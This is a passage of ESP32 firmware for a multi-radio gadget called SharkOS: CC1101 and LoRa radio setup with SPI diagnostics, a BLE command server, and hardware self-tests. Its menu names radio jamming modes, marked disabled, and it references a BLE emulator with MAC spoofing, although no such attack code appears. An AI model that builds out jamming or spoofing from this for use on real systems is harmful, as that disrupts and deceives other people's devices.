  Serial.println("deviceSetup: initializing CC1101 #1");
  {
    bool initOk = false;
    for (int attempt = 1; attempt <= 3 && !initOk; attempt++) {
      // Make sure no SPI peripheral owns these pins yet — the MISO diagnostic
      // below must bit-bang the pin as plain GPIO before anything attaches
      // the GPIO matrix routing to it. resetSpiInit() forces the driver's own
      // SpiStart() (invoked lazily by SpiStrobe below) to redo _spiBus->begin()
      // instead of assuming a still-live bus from a previous attempt.
      SPI.end();
      cc1101_driver_1.resetSpiInit();
      delay(5 * attempt);

      // ── Manual MISO diagnostic (read as plain GPIO before SPI claims the pin) ──
      // Briefly configure MISO as a pulldown input so we can digitalRead() it.
      pinMode(CC1101_1_CS,   OUTPUT);
      pinMode(CC1101_1_MISO, INPUT_PULLDOWN);
      digitalWrite(CC1101_1_CS, HIGH);
      delayMicroseconds(100);

      // CS LOW → chip should pull MISO low when it's ready (chip-select acknowledge)
      digitalWrite(CC1101_1_CS, LOW);
      unsigned long tw = millis();
      while (digitalRead(CC1101_1_MISO) && (millis() - tw < 200)) delayMicroseconds(10);
      bool chipReady = !digitalRead(CC1101_1_MISO);
      Serial.printf("[CC1101_1 #%d] MISO after CS assert: %s (waited %lums)\n",
                    attempt, chipReady ? "LOW=chip present" : "HIGH=stuck/absent", millis() - tw);
      digitalWrite(CC1101_1_CS, HIGH);
      pinMode(CC1101_1_MISO, INPUT);
      delayMicroseconds(50);

      // ── Send SRES without blocking MISO poll ────────────────────────────
      // setSpiPin / setGDO store pin numbers for later SPI calls. Do NOT call
      // SPI.begin() here ourselves — SpiStrobe() below triggers the driver's
      // own SpiStart(), which is the single authoritative _spiBus->begin()
      // call (with ss=-1, so CS stays under our manual digitalWrite() control
      // instead of the hardware auto-CS). Calling SPI.begin() a second time
      // here would make SpiStart()'s first-run pinMode() calls detach the
      // GPIO matrix routing right after it's attached, crashing the ESP32 on
      // the very next _spiBus->transfer().
      cc1101_driver_1.setSpiPin(CC1101_1_SCK, CC1101_1_MISO, CC1101_1_MOSI, CC1101_1_CS);
      cc1101_driver_1.setGDO(CC1101_1_GDO0, CC1101_1_GDO2);
      cc1101_driver_1.SpiStrobe(CC1101_SRES); // reset chip, no MISO wait
      delay(10);   // CC1101 needs ~300 µs; 10 ms is ample margin

      // Configure chip (load full SmartRF register defaults including MCSM0 FS_AUTOCAL)
      cc1101_driver_1.RegConfigSettings();
      cc1101_driver_1.setCCMode(true);
      cc1101_driver_1.setGDO0(CC1101_1_GDO0);
      cc1101_driver_1.setMHZ(433.92);
      delay(5);

      // ── Verify: PARTNUM + write/readback test ───────────────────────────
      byte pn  = cc1101_driver_1.SpiReadStatus(0x30); // PARTNUM: always 0x00
      byte ver = cc1101_driver_1.SpiReadStatus(0x31); // VERSION: 0x14 genuine

      // CHANNR (0x0A) is a writable config register; writing 0x42 and reading
      // it back is the definitive proof that both MOSI and MISO are functional.
      cc1101_driver_1.SpiWriteReg(0x0A, 0x42);
      byte rb     = cc1101_driver_1.SpiReadReg(0x0A);
      bool spiOk  = (rb == 0x42);
      bool chipOk = (pn == 0x00 && ver != 0x00 && ver != 0xFF);

      Serial.printf("[CC1101_1 init #%d] PARTNUM=0x%02X VER=0x%02X chip=%s | w=0x42 r=0x%02X spi=%s\n",
                    attempt, pn, ver, chipOk ? "OK" : "FAIL", rb, spiOk ? "OK" : "FAIL");

      if (chipOk && spiOk) {
        initOk = true;
        radioOk_cc1101_1 = true;
        cc1101_driver_1.SpiWriteReg(0x0A, 0x00); // restore CHANNR default
        Serial.printf("[CC1101_1 init] SUCCESS on attempt %d\n", attempt);
      } else {
        if (!chipOk) Serial.println("[CC1101_1 init] bad PARTNUM/VER — chip not detected on SPI bus");
        if (!spiOk)  Serial.println("[CC1101_1 init] write/readback mismatch — MOSI or MISO wiring issue");
      }
    }
    if (!initOk) {
      radioOk_cc1101_1 = false;
      Serial.println("[CC1101_1 init] ALL ATTEMPTS FAILED");
      Serial.println("[CC1101_1 init] Check: VCC=3.3V on CC1101_1, SCK=GPIO12, MISO=GPIO13, MOSI=GPIO11, CS=GPIO14");
    }
  }
  delay(10); // yield to WDT

  // Init CC1101 #2 — uses its own HSPI (SPI3) bus so it cannot conflict with driver_1's FSPI
  Serial.println("deviceSetup: initializing CC1101 #2");
  cc1101_driver_2.setSPIBus(&cc1101_spi2);  // assign SPI3 before Init()
  cc1101_driver_2.setSpiPin(CC1101_2_SCK, CC1101_2_MISO, CC1101_2_MOSI, CC1101_2_CS);
  cc1101_driver_2.setGDO(CC1101_2_GDO0, CC1101_2_GDO2);
  cc1101_driver_2.Init();
  cc1101_driver_2.setCCMode(true);
  cc1101_driver_2.setGDO0(CC1101_2_GDO0);
  cc1101_driver_2.setMHZ(433.92);
  {
    byte pn = cc1101_driver_2.SpiReadStatus(0x30);
    byte ver = cc1101_driver_2.SpiReadStatus(0x31);
    radioOk_cc1101_2 = (pn == 0x00 && ver != 0x00 && ver != 0xFF);
    Serial.printf("CC1101 #2 PARTNUM=0x%02X VERSION=0x%02X %s\n", pn, ver, radioOk_cc1101_2 ? "OK" : "FAIL");
  }

  // LoRa init — deferred to first use (lora.begin() is called by the scan
  // handler in events.ino or the radio test in subghz_control.ino).
  // The LLCC68 shares HSPI with CC1101 #2; CC1101 #2 must be idled before
  // any LoRa SPI traffic.
  // Configure RF switch control pins (RXEN/TXEN) — persists in Module, no SPI needed
  lora.setRfSwitchPins(L_RXEN, L_TXEN);
  Serial.println("deviceSetup: LoRa (LLCC68) init deferred to first use (shares HSPI with CC1101 #2)");




  deactivateSD();
  deactivateNRF1();
  deactivateNRF2();
  deactivateCC1101();
  deactivateLoRa();

  // ── Side-by-side RSSI sanity check at a common frequency ──
  // Puts both radios in OOK RX on 433.92 MHz for 5 ms and reads RSSI.
  // If CC1101_1 reports the exact same constant while CC1101_2 varies this
  // confirms CC1101_1's SPI writes (setMHZ / SpiStrobe) are not reaching the chip.
  Serial.println("deviceSetup: CC1101 RSSI sanity check at 433.92 MHz OOK");
  {
    // CC1101 #1
    cc1101_driver_1.SpiStrobe(CC1101_SIDLE);
    cc1101_driver_1.setModulation(2); // OOK
    cc1101_driver_1.setMHZ(433.92);
    cc1101_driver_1.SpiStrobe(CC1101_SRX);
    delay(5);
    byte r1a = cc1101_driver_1.SpiReadStatus(0x34); // RSSI
    byte m1  = cc1101_driver_1.SpiReadStatus(0x35) & 0x1F; // MARCSTATE
    cc1101_driver_1.SpiStrobe(CC1101_SIDLE);
    cc1101_driver_1.SpiStrobe(CC1101_SRX);
    delay(5);
    byte r1b = cc1101_driver_1.SpiReadStatus(0x34); // second reading
    cc1101_driver_1.SpiStrobe(CC1101_SIDLE);
    int dbm1a = (r1a >= 128) ? ((int)r1a - 256)/2 - 74 : (int)r1a/2 - 74;
    int dbm1b = (r1b >= 128) ? ((int)r1b - 256)/2 - 74 : (int)r1b/2 - 74;
    Serial.printf("[SanityCheck] CC1101_1: MARCSTATE=0x%02X rssi1=0x%02X(%d dBm) rssi2=0x%02X(%d dBm) %s\n",
                  m1, r1a, dbm1a, r1b, dbm1b,
                  (r1a == r1b) ? "STUCK (possible SPI write failure)" : "varying (good)");

    // CC1101 #2
    cc1101_driver_2.SpiStrobe(CC1101_SIDLE);
    cc1101_driver_2.setModulation(2);
    cc1101_driver_2.setMHZ(433.92);
    cc1101_driver_2.SpiStrobe(CC1101_SRX);
    delay(5);
    byte r2a = cc1101_driver_2.SpiReadStatus(0x34);
    byte m2  = cc1101_driver_2.SpiReadStatus(0x35) & 0x1F;
    cc1101_driver_2.SpiStrobe(CC1101_SIDLE);
    cc1101_driver_2.SpiStrobe(CC1101_SRX);
    delay(5);
    byte r2b = cc1101_driver_2.SpiReadStatus(0x34);
    cc1101_driver_2.SpiStrobe(CC1101_SIDLE);
    int dbm2a = (r2a >= 128) ? ((int)r2a - 256)/2 - 74 : (int)r2a/2 - 74;
    int dbm2b = (r2b >= 128) ? ((int)r2b - 256)/2 - 74 : (int)r2b/2 - 74;
    Serial.printf("[SanityCheck] CC1101_2: MARCSTATE=0x%02X rssi1=0x%02X(%d dBm) rssi2=0x%02X(%d dBm) %s\n",
                  m2, r2a, dbm2a, r2b, dbm2b,
                  (r2a == r2b) ? "STUCK (possible SPI write failure)" : "varying (good)");

    // Frequency-jump test: tune CC1101_1 to two very different frequencies and read RSSI.
    // If both readings are identical, setMHZ() isn't working (SPI writes failing).
    cc1101_driver_1.SpiStrobe(CC1101_SIDLE);
    cc1101_driver_1.setMHZ(400.0);
    cc1101_driver_1.SpiStrobe(CC1101_SRX);
    delay(5);
    byte rLow = cc1101_driver_1.SpiReadStatus(0x34);
    cc1101_driver_1.SpiStrobe(CC1101_SIDLE);
    cc1101_driver_1.setMHZ(470.0);
    cc1101_driver_1.SpiStrobe(CC1101_SRX);
    delay(5);
    byte rHigh = cc1101_driver_1.SpiReadStatus(0x34);
    cc1101_driver_1.SpiStrobe(CC1101_SIDLE);
    Serial.printf("[SanityCheck] CC1101_1 freq-jump: 400MHz=0x%02X 470MHz=0x%02X — %s\n",
                  rLow, rHigh,
                  (rLow == rHigh)
                    ? "SAME VALUE — setMHZ() has no effect; SPI writes not reaching chip"
                    : "different — frequency tuning works");
  }

  Serial.println("deviceSetup: radios initialized");
  delay(10); // yield to WDT

  // Initialize transceiver wrappers now that hardware objects exist
  // We do this BEFORE BLE init to ensure no resource conflicts
  initTransceivers();

  Serial.println("deviceSetup: checking peripherals");
  delay(100); // brief settle
  checksysdevices();
  delay(100); 
  Serial.println("deviceSetup: peripherals checked");

  
  Serial.println("deviceSetup: serial already initialized");

    // USB.begin(); // disabled for headless / compile-only builds
    //Keyboard.begin();

    // BLE Server for app control
    Serial.println("deviceSetup: BLE init");
    delay(50); // yield to WDT
    bleRebuildServer();

    // Load persistent pairing state (must be after start; do not notify with 0 clients)
    prefs.begin("sharkos", false);
    paired = prefs.getBool("paired", false);
    pairingMode = false;
    if (paired) {
      Serial.println("Device previously paired (auth found)");
      if (pStatusChar) pStatusChar.setValue(String("paired:yes"));
    }

  // Load saved WiFi+MQTT config and start background connection (non-blocking)
  wifiMqttSetup();

  Serial.println("deviceSetup: COMPLETE");
}

void bleRebuildServer() {
  BLE.begin("SharkOS");
  BLE.setMTU(517);
  pServer = BLE.createServer();
  pServer.onConnect([](BLEServer &s, const BLEConnInfo &conn) {
    if (g_activeTransport == XPORT_WIFI) {
      Serial.println("BLE connect refused — WiFi transport is active");
      s.disconnect(conn.getHandle());
      return;
    }
    anyConnected = true;
    Serial.println("BLE client connected");
    if (paired) pairingMode = false;
  });
  pServer.onDisconnect([](BLEServer &s, const BLEConnInfo &conn, uint8_t reason) {
    anyConnected = false;
    Serial.println("BLE client disconnected");
  });
  pServer.advertiseOnDisconnect(true);

  BLEService pService = pServer.createService(BLEUUID(BLE_SERVICE_UUID));
  pMenuChar = pService.createCharacteristic(BLEUUID(BLE_MENU_CHAR_UUID),
                BLEProperty::Read, BLEPermission::ReadOpen);
  pCmdChar = pService.createCharacteristic(BLEUUID(BLE_CMD_CHAR_UUID),
                BLEProperty::Write | BLEProperty::WriteNR, BLEPermission::WriteOpen);
  pStatusChar = pService.createCharacteristic(BLEUUID(BLE_STATUS_CHAR_UUID),
                BLEProperty::Read | BLEProperty::Notify, BLEPermission::ReadOpen);
  pStatusChar.onSubscribe([](BLECharacteristic &c, const BLEConnInfo &conn, uint16_t subVal) {
    g_statusNotifyOn = (subVal != 0);
  });

  String menuJson = "{\"menu\":[\"CC1101 Read\",\"CC1101 Jam (disabled)\",\"LoRa Read\",\"LoRa Jam (disabled)\",\"IR Send\",\"NFC Read\"]}";
  pMenuChar.setValue(menuJson);

  pCmdChar.onWrite([](BLECharacteristic &c, const BLEConnInfo &conn) {
    String s = bleReadValue(c);
    if (s.length() > 0) {
      Serial.print("BLE Command received: ");
      Serial.println(s);
      bluetooth_receive_command(s);
    }
  });

  pServer.start();
  BLEAdvertising pAdvertising = BLE.getAdvertising();
  pAdvertising.addServiceUUID(BLEUUID(BLE_SERVICE_UUID));
  pAdvertising.start(0);
  Serial.println("BLE advertising started");
}

// Example helper: send a small test RadioSignal via first CC1101
void sendTestSignalViaCC1101() {
  if (!cc1101Tx) return;
  std::vector<uint8_t> payload = { 0x01, 0x02, 0x03, 0x04 };
  cc1101Tx->sendPacket(payload, 433.0, -42, "test");
}


#line 1 "C:\\Users\\legoc\\Desktop\\Code_Projects\\SharkOS\\main\\hw_diag.ino"
// ─────────────────────────────────────────────────────────────────────────
// Real-world hardware self-test & boot diagnostics (hw_diag.ino)
//
// Exercises the ACTUAL firmware functions and hardware peripherals:
//   1. CC1101 bidirectional RF loopback: Radio 1 -> Radio 2, then Radio 2 -> Radio 1
//   2. BLE real-world scan via blescanner_scan() + emulator start/stop check
//   3. Wi-Fi real-world 2.4 GHz scan via WiFi.scanNetworks()
//   4. LoRa (LLCC68) real TX (TX_DONE) + RX ambient RSSI + HSPI coexistence
//   5. NFC (PN532) live FW read + SAMConfig + passive ISO14443A poll + FSPI coexistence
//   6. IR TX (NEC send) + RX check
//   7. nRF24 probe (optional: RPD sweep if attached, else "nc")
//   8. ADC / Oscilloscope real analogRead(ANALOG_PIN) sampling
// ─────────────────────────────────────────────────────────────────────────

#include "globals.h"
#include "commands.h"
#include <ArduinoJson.h>
#include <WiFi.h>

extern ELECHOUSE_CC1101 cc1101_driver_1;
extern ELECHOUSE_CC1101 cc1101_driver_2;
extern LLCC68 lora;
extern Adafruit_PN532 nfc;
extern RF24 radio1;
extern String ble_emulate_start(const String &name, const String &serviceUuid,
                                const String &manufacturerHex, const String &macStr,
                                bool spoofMac, const String &rawHex,
                                uint32_t durationMs, uint16_t goes,
                                bool maxPower);
extern String ble_emulate_stop();

// Cached diagnostic results (populated by hwDiagRunAll / boot diagnostics)
HwDiagResult g_hwDiag;
String       g_bootDiagJson = "";
bool         g_bootDiagRunning = false;
bool         g_bootDiagDone    = false;
bool         g_bootDiagPendingAck = false; // true after boot diag until paired

static void diagBlinkYellowStep() {
  if (!g_bootDiagRunning) return;
  static bool on = false;
  on = !on;
  setColor(on ? 255 : 0, on ? 200 : 0, 0);
}

// Helper: convert CC1101 raw RSSI register to dBm
static int cc1101RawToDbm(byte rssi_raw) {
  return (rssi_raw >= 128) ? ((int)rssi_raw - 256) / 2 - 74 : (int)rssi_raw / 2 - 74;
}

// Configure both CC1101 radios identically for RF loopback.
// mod: 0 = 2-FSK, 2 = ASK/OOK
static void setupCc1101Pair(byte mod, float drateKbaud, float freqMhz) {
  // Deassert shared SPI peers first
  digitalWrite(PN532SS_PIN, HIGH);
  digitalWrite(CSN1_PIN, HIGH);
  digitalWrite(LORA_NSS, HIGH);
  delay(2);

  cc1101_driver_1.SpiStrobe(CC1101_SRES);
  cc1101_driver_2.SpiStrobe(CC1101_SRES);
  delay(10);

  ELECHOUSE_CC1101 *drvs[2] = { &cc1101_driver_1, &cc1101_driver_2 };
  int gdos[2] = { CC1101_1_GDO0, CC1101_2_GDO0 };

  for (int i = 0; i < 2; i++) {
    // CRITICAL: RegConfigSettings() loads MCSM0=0x18 (FS_AUTOCAL on IDLE->RX/TX),
    // AGCCTRL, FOCCFG, BSCFG, FSCTRL1, FSCAL, and TEST registers wiped by SRES!
    drvs[i]->RegConfigSettings();
    drvs[i]->setCCMode(true);
    drvs[i]->setPacketLength(61);
    drvs[i]->setGDO0(gdos[i]);
    drvs[i]->setModulation(mod);
    drvs[i]->setDRate(drateKbaud);
    if (mod == 0) {
      drvs[i]->setDeviation(25.390625);
      drvs[i]->setRxBW(101.562500);
    } else {
      drvs[i]->setRxBW(203.125000);
    }
    drvs[i]->setPRE(4);               // 8 preamble bytes
    drvs[i]->setSyncMode(2);          // 16/16 sync word bits
    drvs[i]->setSyncWord(0xD3, 0x91);
    drvs[i]->setCrc(true);
    drvs[i]->setCRC_AF(false);
    drvs[i]->setPA(0);                // 0 dBm avoids near-field RX clipping
    drvs[i]->setMHZ(freqMhz);
  }
  delay(10);
}

// Restore both CC1101 radios to idle/default ASK 433.92 MHz after tests
static void restoreCc1101Defaults() {
  ELECHOUSE_CC1101 *drvs[2] = { &cc1101_driver_1, &cc1101_driver_2 };
  int gdos[2] = { CC1101_1_GDO0, CC1101_2_GDO0 };
  for (int i = 0; i < 2; i++) {
    drvs[i]->SpiStrobe(CC1101_SIDLE);
    drvs[i]->SpiStrobe(CC1101_SFRX);
    drvs[i]->SpiStrobe(CC1101_SFTX);
    drvs[i]->setCCMode(true);
    drvs[i]->setPacketLength(61);
    drvs[i]->setGDO0(gdos[i]);
    drvs[i]->setModulation(2);
    drvs[i]->setMHZ(433.92);
    drvs[i]->SpiStrobe(CC1101_SIDLE);
  }
}

// Production CC1101 TX helper shared by CMD_SUBGHZ_PACKET_SEND and self-tests.
// Ensures MCSM0 FS_AUTOCAL, PKTLEN, sync word, PA, and modulation are always valid.
bool cc1101TransmitPacket(ELECHOUSE_CC1101 &drv, int gdo0pin, float freqMhz,
                          const String &mod, const uint8_t *buf, int len) {
  if (!buf || len <= 0 || len > 60) return false;
  digitalWrite(PN532SS_PIN, HIGH);
  digitalWrite(CSN1_PIN, HIGH);
  digitalWrite(LORA_NSS, HIGH);
  drv.SpiStrobe(CC1101_SRES);
  delay(8);
  drv.RegConfigSettings();
  drv.setCCMode(true);
  drv.setPacketLength(61);
  drv.setGDO0(gdo0pin);
  byte m = 2; // OOK/ASK default
  if (mod.equalsIgnoreCase("2-FSK") || mod.equalsIgnoreCase("FSK")) m = 0;
  else if (mod.equalsIgnoreCase("GFSK")) m = 1;
  else if (mod.equalsIgnoreCase("MSK")) m = 4;
  drv.setModulation(m);
  drv.setDRate(9.6f);
  if (m == 0 || m == 1) drv.setDeviation(25.390625f);
  drv.setPRE(4);
  drv.setSyncMode(2);
  drv.setSyncWord(0xD3, 0x91);
  drv.setCrc(true);
  drv.setPA(0);
  drv.setMHZ(freqMhz);
  delay(5);
  drv.SpiStrobe(CC1101_SIDLE);
  drv.SpiStrobe(CC1101_SFTX);
  drv.SendData((byte *)buf, (byte)len, 120);
  drv.SpiStrobe(CC1101_SIDLE);
  return true;
}

// Generic single-direction RF loopback: txDrv sends `msg`, rxDrv receives and validates
// exact payload AND hardware CRC_OK bit (status[1] & 0x80).
static bool tryBidirectionalLoopback(ELECHOUSE_CC1101 &txDrv,
                                     ELECHOUSE_CC1101 &rxDrv,
                                     const char *label,
                                     const char *msg,
                                     int dwellMs,
                                     int &outRssiDbm) {
  byte buf[64];
  byte status[2] = {0, 0};
  int len = (int)strlen(msg);
  outRssiDbm = -128;

  txDrv.SpiStrobe(CC1101_SIDLE);
  txDrv.SpiStrobe(CC1101_SFTX);
  rxDrv.SpiStrobe(CC1101_SIDLE);
  rxDrv.SpiStrobe(CC1101_SFRX);

  // Arm receiver and let PLL/AGC settle
  rxDrv.SetRx();
  delay(40);

  // Transmit real packet
  txDrv.SendData((byte *)msg, (byte)len, dwellMs);
  delay(dwellMs + 40);

  byte rssiRaw = rxDrv.SpiReadStatus(CC1101_RSSI);
  outRssiDbm = cc1101RawToDbm(rssiRaw);

  byte rxBytes = rxDrv.SpiReadStatus(CC1101_RXBYTES) & 0x7F;
  Serial.printf("[HWDiag][CC1101] %s: rxBytes=%d expected=%d rssi=%d dBm\n",
                label, rxBytes, len, outRssiDbm);

  if (rxBytes >= (byte)(len + 3)) {
    byte pktLen = rxDrv.SpiReadReg(CC1101_RXFIFO);
    if (pktLen == (byte)len && pktLen <= sizeof(buf)) {
      rxDrv.SpiReadBurstReg(CC1101_RXFIFO, buf, pktLen);
      rxDrv.SpiReadBurstReg(CC1101_RXFIFO, status, 2); // appended RSSI + LQI/CRC_OK
      rxDrv.SpiStrobe(CC1101_SIDLE);
      rxDrv.SpiStrobe(CC1101_SFRX);
      bool crcOk = (status[1] & 0x80) != 0;
      int pktRssi = cc1101RawToDbm(status[0]);
      outRssiDbm = pktRssi;
      if (crcOk && memcmp(buf, msg, len) == 0) {
        Serial.printf("[HWDiag][CC1101] %s: MATCH \"%s\" CRC=OK (pktRSSI %d dBm)\n",
                      label, msg, pktRssi);
        return true;
      }
      Serial.printf("[HWDiag][CC1101] %s: mismatch/badCRC (crc=%d len=%d hex=", label, crcOk ? 1 : 0, pktLen);
      for (int k = 0; k < pktLen && k < 16; k++) Serial.printf("%02X", buf[k]);
      Serial.println(")");
    } else {
      Serial.printf("[HWDiag][CC1101] %s: bad pktLen=%d rxBytes=%d — flushing\n",
                    label, pktLen, rxBytes);
      rxDrv.SpiStrobe(CC1101_SIDLE);
      rxDrv.SpiStrobe(CC1101_SFRX);
    }
  } else if (rxBytes > 0) {
    rxDrv.SpiStrobe(CC1101_SIDLE);
    rxDrv.SpiStrobe(CC1101_SFRX);
  }
  return false;
}

// Prove real-world RF scanning: measure quiet noise floor on rxDrv, then TX carrier
// from txDrv at 433.0 MHz and verify rxDrv's sweep detects >= +15 dB signal spike.
static bool proveCc1101ScanDetectsSignal(ELECHOUSE_CC1101 &txDrv,
                                          ELECHOUSE_CC1101 &rxDrv,
                                          const char *label,
                                          int &outDeltaDb) {
  rxDrv.SpiStrobe(CC1101_SIDLE);
  rxDrv.setMHZ(433.0f);
  rxDrv.SpiStrobe(CC1101_SRX);
  delay(15);
  int baseDbm = cc1101RawToDbm(rxDrv.SpiReadStatus(CC1101_RSSI));

  // TX burst of 0xAA preamble/carrier bytes from txDrv
  byte burst[50];
  memset(burst, 0xAA, sizeof(burst));
  txDrv.SpiStrobe(CC1101_SIDLE);
  txDrv.SpiStrobe(CC1101_SFTX);
  txDrv.setMHZ(433.0f);
  txDrv.SpiWriteReg(CC1101_TXFIFO, sizeof(burst));
  txDrv.SpiWriteBurstReg(CC1101_TXFIFO, burst, sizeof(burst));
  txDrv.SpiStrobe(CC1101_STX);

  int peakDbm = -130;
  for (int i = 0; i < 60; i++) {
    int d = cc1101RawToDbm(rxDrv.SpiReadStatus(CC1101_RSSI));
    if (d > peakDbm) peakDbm = d;
    delayMicroseconds(250);
  }
  txDrv.SpiStrobe(CC1101_SIDLE);
  txDrv.SpiStrobe(CC1101_SFTX);
  rxDrv.SpiStrobe(CC1101_SIDLE);

  outDeltaDb = peakDbm - baseDbm;
  bool ok = (outDeltaDb >= 15);
  Serial.printf("[HWDiag][ScanProof] %s: floor=%d dBm peak=%d dBm delta=+%d dB => %s\n",
                label, baseDbm, peakDbm, outDeltaDb, ok ? "PASS" : "FAIL");
  return ok;
}

// ── Test 1: CC1101 Bidirectional RF Loopback (1->2 AND 2->1) ──────────────
bool hwDiagTestCc1101() {
  Serial.println("[HWDiag] === 1. CC1101 Bidirectional RF Loopback ===");
  diagBlinkYellowStep();

  byte pn1 = cc1101_driver_1.SpiReadStatus(0x30);
  byte v1  = cc1101_driver_1.SpiReadStatus(0x31);
  byte pn2 = cc1101_driver_2.SpiReadStatus(0x30);
  byte v2  = cc1101_driver_2.SpiReadStatus(0x31);
  bool spi1 = (pn1 == 0x00 && v1 != 0x00 && v1 != 0xFF);
  bool spi2 = (pn2 == 0x00 && v2 != 0x00 && v2 != 0xFF);
  radioOk_cc1101_1 = spi1;
  radioOk_cc1101_2 = spi2;
  Serial.printf("[HWDiag][CC1101] SPI: #1(PN=0x%02X V=0x%02X %s)  #2(PN=0x%02X V=0x%02X %s)\n",
                pn1, v1, spi1 ? "OK" : "FAIL", pn2, v2, spi2 ? "OK" : "FAIL");

  if (!spi1 || !spi2) {
    g_hwDiag.cc1101_1to2 = false;
    g_hwDiag.cc1101_2to1 = false;
    return false;
  }

  // Try 2-FSK 9.6 kbaud first, then ASK 9.6 kbaud if needed
  const byte  mods[2]      = { 0, 2 };
  const char *modNames[2]  = { "2-FSK", "ASK" };
  bool ok12 = false;
  bool ok21 = false;
  int rssi12 = -128;
  int rssi21 = -128;
  String passMod = "";

  for (int m = 0; m < 2 && !(ok12 && ok21); m++) {
    Serial.printf("[HWDiag][CC1101] Configuring %s @ 433.0 MHz (9.6 kbaud)\n", modNames[m]);
    setupCc1101Pair(mods[m], 9.6f, 433.0f);

    if (!ok12) {
      for (int a = 0; a < 3 && !ok12; a++) {
        diagBlinkYellowStep();
        ok12 = tryBidirectionalLoopback(cc1101_driver_1, cc1101_driver_2,
                                        "1->2", "SHARK12", 120, rssi12);
        if (!ok12) delay(25);
      }
    }

    if (!ok21) {
      for (int a = 0; a < 3 && !ok21; a++) {
        diagBlinkYellowStep();
        ok21 = tryBidirectionalLoopback(cc1101_driver_2, cc1101_driver_1,
                                        "2->1", "SHARK21", 120, rssi21);
        if (!ok21) delay(25);
      }
    }

    if (ok12 && ok21) {
      passMod = modNames[m];
    }
  }

  // Also prove real RF spectrum scanning detects >= +15 dB carrier in BOTH directions
  // AND prove production cc1101TransmitPacket() path delivers CRC-OK payload!
  int scanDelta1 = 0, scanDelta2 = 0;
  bool scan1Ok = false, scan2Ok = false, prodTxOk = false;
  if (ok12 && ok21) {
    setupCc1101Pair(0, 9.6f, 433.0f);
    scan1Ok = proveCc1101ScanDetectsSignal(cc1101_driver_2, cc1101_driver_1, "R1-scan(TX=R2)", scanDelta1);
    scan2Ok = proveCc1101ScanDetectsSignal(cc1101_driver_1, cc1101_driver_2, "R2-scan(TX=R1)", scanDelta2);

    // Production TX path check: arm R2, call cc1101TransmitPacket() on R1
    cc1101_driver_2.SpiStrobe(CC1101_SIDLE);
    cc1101_driver_2.SpiStrobe(CC1101_SFRX);
    cc1101_driver_2.SetRx();
    delay(30);
    const char *prodMsg = "PRODTX!";
    cc1101TransmitPacket(cc1101_driver_1, CC1101_1_GDO0, 433.0f, "2-FSK", (const uint8_t *)prodMsg, 7);
    delay(40);
    byte rxB = cc1101_driver_2.SpiReadStatus(CC1101_RXBYTES) & 0x7F;
    if (rxB >= 10) {
      byte pLen = cc1101_driver_2.SpiReadReg(CC1101_RXFIFO);
      byte pBuf[16] = {0}, pSt[2] = {0};
      if (pLen == 7) {
        cc1101_driver_2.SpiReadBurstReg(CC1101_RXFIFO, pBuf, 7);
        cc1101_driver_2.SpiReadBurstReg(CC1101_RXFIFO, pSt, 2);
        prodTxOk = ((pSt[1] & 0x80) != 0) && (memcmp(pBuf, prodMsg, 7) == 0);
      }
    }
    Serial.printf("[HWDiag][ProdTX] cc1101TransmitPacket -> R2 CRC+Match: %s\n", prodTxOk ? "PASS" : "FAIL");
  }

  restoreCc1101Defaults();

  g_hwDiag.cc1101_1to2 = ok12 && scan2Ok && prodTxOk;
  g_hwDiag.cc1101_2to1 = ok21 && scan1Ok;
  g_hwDiag.cc1101_rssi_12 = rssi12;
  g_hwDiag.cc1101_rssi_21 = rssi21;
  g_hwDiag.cc1101_mod = passMod.length() ? passMod : "none";

  Serial.printf("[HWDiag][CC1101] Final Proof: 1->2=%s(%ddBm) 2->1=%s(%ddBm) scanR1=+%ddB scanR2=+%ddB prodTX=%s\n",
                g_hwDiag.cc1101_1to2 ? "PASS" : "FAIL", rssi12,
                g_hwDiag.cc1101_2to1 ? "PASS" : "FAIL", rssi21,
                scanDelta1, scanDelta2, prodTxOk ? "PASS" : "FAIL");
  return g_hwDiag.cc1101_1to2 && g_hwDiag.cc1101_2to1;
}

// ── Test 2: BLE Real-World Scan (blescanner_scan) + Emulator Sanity ──────
bool hwDiagTestBle() {
  Serial.println("[HWDiag] === 2. BLE Real-World Scan & Emulator ===");
  diagBlinkYellowStep();

  blescanner_devices.clear();
  blescanner_scan(); // calls the ACTUAL SharkOS BLE scanner (5s async passive scan)

  // Wait for the 5s async scan to finish while blinking yellow & feeding WDT
  unsigned long startMs = millis();
  while (millis() - startMs < 5600) {
    diagBlinkYellowStep();
    delay(250);
  }

  int count = (int)blescanner_devices.size();
  int bestRssi = -128;
  String bestName = "";
  for (int i = 0; i < count; i++) {
    const auto &d = blescanner_devices[i];
    if (i < 6) {
      Serial.printf("[HWDiag][BLE]   #%d %s (%s) RSSI=%d manuf=%s\n",
                    i + 1, d.name.c_str(), d.address.c_str(), d.rssi, d.manufacturer.c_str());
    }
    if (d.rssi > bestRssi) {
      bestRssi = d.rssi;
      bestName = d.name;
    }
  }
  Serial.printf("[HWDiag][BLE] Found %d BLE device(s)\n", count);

  // Also test BLE emulator start -> stop (verifies advertising control & SharkOS restore)
  String emuStart = ble_emulate_start("SharkDiagTest", "", "", "", false, "", 0, 0);
  delay(80);
  String emuStop  = ble_emulate_stop();
  bool emuOk = (emuStart.indexOf("\"active\":true") >= 0) &&
               (emuStop.indexOf("\"active\":false") >= 0);
  Serial.printf("[HWDiag][BLE] Emulator start/stop: %s\n", emuOk ? "PASS" : "FAIL");

  g_hwDiag.ble_scan_ok = (count > 0);
  g_hwDiag.ble_count   = count;
  g_hwDiag.ble_emu_ok  = emuOk;
  return g_hwDiag.ble_scan_ok && emuOk;
}

// ── Test 3: Wi-Fi Real-World Scan (2.4 GHz AP Discovery) ─────────────────
bool hwDiagTestWifi() {
  Serial.println("[HWDiag] === 3. Wi-Fi Real-World Scan ===");
  diagBlinkYellowStep();

  // Keep AP_STA mode so SharkOS-LINK control AP stays intact
  if (WiFi.getMode() == WIFI_MODE_NULL) {
    WiFi.mode(WIFI_STA);
  }
  int n = WiFi.scanNetworks(false, true, false, 200, 0);
  int count = (n > 0) ? n : 0;
  int bestRssi = -128;
  String bestSsid = "";
  for (int i = 0; i < count; i++) {
    int r = WiFi.RSSI(i);
    if (i < 6) {
      Serial.printf("[HWDiag][WiFi]  #%d \"%s\" ch=%d RSSI=%d\n",
                    i + 1, WiFi.SSID(i).c_str(), WiFi.channel(i), r);
    }
    if (r > bestRssi) {
      bestRssi = r;
      bestSsid = WiFi.SSID(i);
    }
  }
  WiFi.scanDelete();
